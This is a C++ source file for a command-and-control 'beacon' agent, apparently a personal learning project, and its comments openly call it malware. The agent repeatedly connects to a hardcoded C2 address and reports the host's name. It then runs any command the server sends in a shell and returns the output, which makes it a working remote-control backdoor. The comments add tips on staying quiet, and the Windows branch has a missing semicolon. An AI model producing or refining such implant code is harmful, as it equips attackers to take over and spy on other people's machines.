//remember every thing is interconnected check protocol.h if you want to see the MsgType struct
//check net.h for the send_all , sned_frame _recv_all and _recv_frame functions
//every ifdef is to tell the compiler what to do for each OS since networking is different in windows than linux and mac
//anything you don't understand ask me or ask jeeve's(jeeve's was a web engine before google) fun fact
//we want platform independence 
//plus wait soon i am writing a custom linux driver
#ifdef _WIN32
    #include <winsock2.h>
    #include <ws2tcpip.h> //windows inet_pton()
    #include <windows.h>
#else
    #include <arpa/inet.h>
    #include <sys/socket.h>
    #include <unistd.h>
#endif


#include <cstdio> //printf() in cpp
#include <cstring> //memset() in cpp
#include "net.h"


// -----config ------
//right now the following is hardoded sha soooo----------------------------------
static const char*  C2_HOST = "127.0.0.1";
static const uint16_t C2_PORT = 4444;
static const int BEACON_SLEEP = 5;
//-------------------------------------------------------------------------------

//platform init
//on windows you must call WSAStartup before any socket call.
//on Linux/macos, nothing is needed - sockets are just file descriptors
//returns false if init fails
bool platform_init() {
    #ifdef _WIN32
    WSADATA wsa;
    //WSAStartup(version, &wsadata)
    //MAKEWORD(2,2) requires winstock 2.2 the standard since windows 98
    //returns 0 if successful, an error code if it fails

    int err = WSAStartup(MAKEWORD(2,2), &wsa);
    if (err != 0)
    {
        printf("WSAStartup failed: %d\n", err);
        return false;

    }
    #endif
        return true; //for linux: Nothing to do
}

//platform socket close---------------------------------------
void platform_close_socket(socket_t sock){
    #ifdef _WIN32
        closesocket(sock);
    #else
        close(sock);
    #endif
    }

//platform sleep -------------------------------------------------------
void platform_sleep(int seconds){
    #ifdef _WIN32
        Sleep(seconds * 1000);
    #else
        sleep(seconds);
    #endif
}

//Connect to the c2 ---------------------------------------------------------------
//Creates a TCP socket and connects to the c2 server
//Retruns the socket on success, INVALID_SOCK on failure

socket_t connect_to_c2(){
    //AF_INET for ipv4 addresses
    //SOCK_STREAM for TCP connections
    //0 lets the os pick the protocol

    socket_t sock = socket(AF_INET, SOCK_STREAM, 0);
    if (sock == INVALID_SOCK)
    {
        printf("[!] socket() failed!\n");
        return INVALID_SOCK;
    }
    
    //sockaddr_in is the structure for IPv4
    //memset fills the struct with zeros to clear out garbage memory
    
    struct sockaddr_in server_addr;
    memset(&server_addr, 0, sizeof(server_addr));

    server_addr.sin_family = AF_INET;
    server_addr.sin_port = htons(C2_PORT);

    //inet_pton converts string "127.0.0.1" into 4 byte binary representation
    //AF_INET tells it to parse to ipv4
    //returns 1 if the ip is connected to successfully and -1 if the ip is invalid
    if (inet_pton(AF_INET, C2_HOST, &server_addr.sin_addr) != 1)
    {
        printf("[!] inet_pton failed bro invalid or bad ip");
        platform_close_socket(sock);
        return INVALID_SOCK;
    }

    //connect() initiates a 3 way tcp handshake
    //blocks until connected or failed
    //cast to sockaddr* - connect() takes a generic address or struct

    if (connect(sock, (struct sockaddr*)&server_addr, sizeof(server_addr)) < 0)
    {
        printf("[!] connect() failed - server not up?\n");
        platform_close_socket(sock);
        return INVALID_SOCK;

    }
    printf("[+] connected to %s:%d\n", C2_HOST,C2_PORT);
    return sock;
}

//-----get_hostname ------------------------------------------
//fills the buff with the machine's host name , up to the buf_len
//this is the payload of our CHECKIN message

void get_hostname(char* buf, size_t buf_len){
    #ifdef _WIN32
    //GetComputerNameA writes into a buf, takes buf_len as DWORD* (A DWORD (Double Word) is a data type used in computer programming that represents an unsigned 32-bit integer. It can hold positive whole numbers ranging from \(0\) to \(4,294,967,295\).)
        DWORD sz = (DWORD)buf_len;
        if (!GetComputerName(buf, &sz))
        {
            strncpy(buf, "unknown-win", buf_len);
        }
    #else
        if(gethostname(buf, buf_len)){

            strncpy(buf,"Unknown-linux", buf_len);
        }
    #endif
        buf[buf_len -1] = '\0'; //guarantees a null termination
        
    }


//THE BEACON------------------------------------------------------
//This houses the core agent behaviour which is connect -> check in -> receive task/noop(no operation) -> disconnect -> sleep -> repeat

void beacon_loop(){
    char hostname[256];
    get_hostname(hostname, sizeof(hostname));
    printf("[*] Agent Hostname: %s\n", hostname);

    while (true)
    {
        socket_t sock = connect_to_c2();

        if (sock == INVALID_SOCK)
        {
            //server isn't up yet so sleep
            //silent fail: a real agent will be sneaky with this why the FUCK will you print 

            printf("[-] could not connect, retrying in %d\n", BEACON_SLEEP);
            //then we proceed to print what the actual fuck
            platform_sleep(BEACON_SLEEP);
            continue; //back to the top of the loop
        }
        
       
        //CHECKIN-----------------------------------------------------------
        //Payload is just the hostname string (without the null terminator)
        //strlen() gives us the byte count - we don't need to send the null terminator \0 because the server will know the length of the FrameHeader
        uint32_t hostname_len = (uint32_t)strlen(hostname);
        if (!send_frame(sock, MsgType::CHECKIN,hostname, hostname_len))
        {
            printf("[!] CHECKIN send failed \n");
            platform_close_socket(sock);
            platform_sleep(BEACON_SLEEP);
            continue;
        }
        printf("[+] CHECKIN sent (%u bytes)\n", hostname_len);


        //Wait for the server's response
        MsgType resp_type;
        uint8_t* resp_buf = nullptr;
        uint32_t resp_len = 0;

        if (!recv_frame(sock, resp_type, resp_buf, resp_len))
        {
            printf("[!] recv_frame failed\n");
            //if you don't know by now recv will pause the program till a packet comes in not a packet of condiments but a data packet
            platform_close_socket(sock);
            platform_sleep(BEACON_SLEEP);
            continue;
        }
        //---Dispatch on response type-------------------------------------
        switch (resp_type)
        {
        case MsgType::NOOP:
            //server has nothing for us so just go back to sleep
            printf("[*] NOOP received, going back to bed %ds\n", BEACON_SLEEP);
            break;
        case MsgType::TASK:
        {
            //resp_buf contains the command , resp_len contains the length of the command
            //not null terminated- copy it into a local buffer and add \0
            char cmd[512] = {0};
            uint32_t copy_len = resp_len < sizeof(cmd) - 1 ? resp_len : sizeof(cmd) - 1;
            memcpy(cmd, resp_buf, copy_len);
            cmd[copy_len] = '\0'; //null terminateso popen can use it
            printf("[*] Executing: %s\n", cmd);

            //popen() - runs cmd in a shell,returns a FILE* to read stdout from "r" = open for reading (we read the command's output)
            //on Windows this would be _popen(cmd, "r");
#ifdef _WIN32
            FILE* pipe = _popen(cmd ,"r");
#else
            FILE* pipe = popen(cmd, "r");
#endif
            if(!pipe){
                //popen failed - send an error string back as the result
                const char* err  = "popen() failed";
                send_frame(sock, MsgType::RESULT, err, (uint32_t)strlen(err));
                break;
            }
            //Read all output from the command into the buffer
            //commands can produce more than one fread chunk - loop until End of file
            char output[4096] = {0};
            size_t total = 0;
            size_t chunk;

            while ((chunk = fread(output + total/*write into output at current offset*/, 1 /*element size = 1 byte*/, sizeof(output) - total - 1/*space remaining*/, pipe)) > 0)
            {
                total += chunk;
                if(total >= sizeof(output) - 1) break; //buffer full
            }
#ifdef _WIN32
            _pclose(pipe)
#else   
            pclose(pipe); //waits for the command to finish, closes the pipe
#endif
            printf("[*] Sending result (%zu bytes)\n", total);
            //send the output back as a RESULT frame
            //If total == 0, the command produced no output - send empty result
            send_frame(sock, MsgType::RESULT, output, (uint32_t)total);
            break;
        }
        default:
            printf("[!] Unknown message type: 0x%02x\n", (uint8_t)resp_type);
            break;
        }
        //See ehn i don't know why TF this language doesn't have a GC but anyhow sha
        //DON'T FORGET TO CLEAR THE BUFFER WE DON'T WANT OUR MALWARE TO HAVE A SEG FAULT OR WORSE A BUFFER OVERFLOW AND THEN 
        //PEOPLE CAN USE IT TO ATTACK US BACK

        delete[]resp_buf;


        //disconnect each section of the beacon-------------------------------
        //connection per beacon is better and more resiliant than a persistent connection
        //if the server dies and restarts, the agent recovers on the next cycle
        platform_close_socket(sock);
        platform_sleep(BEACON_SLEEP);
    }
}

int main(){
    if (!platform_init())
    {
        return 1;
    }
    printf("[*] C2 AGENT STARTING\n");
    beacon_loop();

    //Unreachable - beacon_loop runs forever
    //on windows, WSACleanup() would go here in a graceful shutdown path


    return 0;
    
}
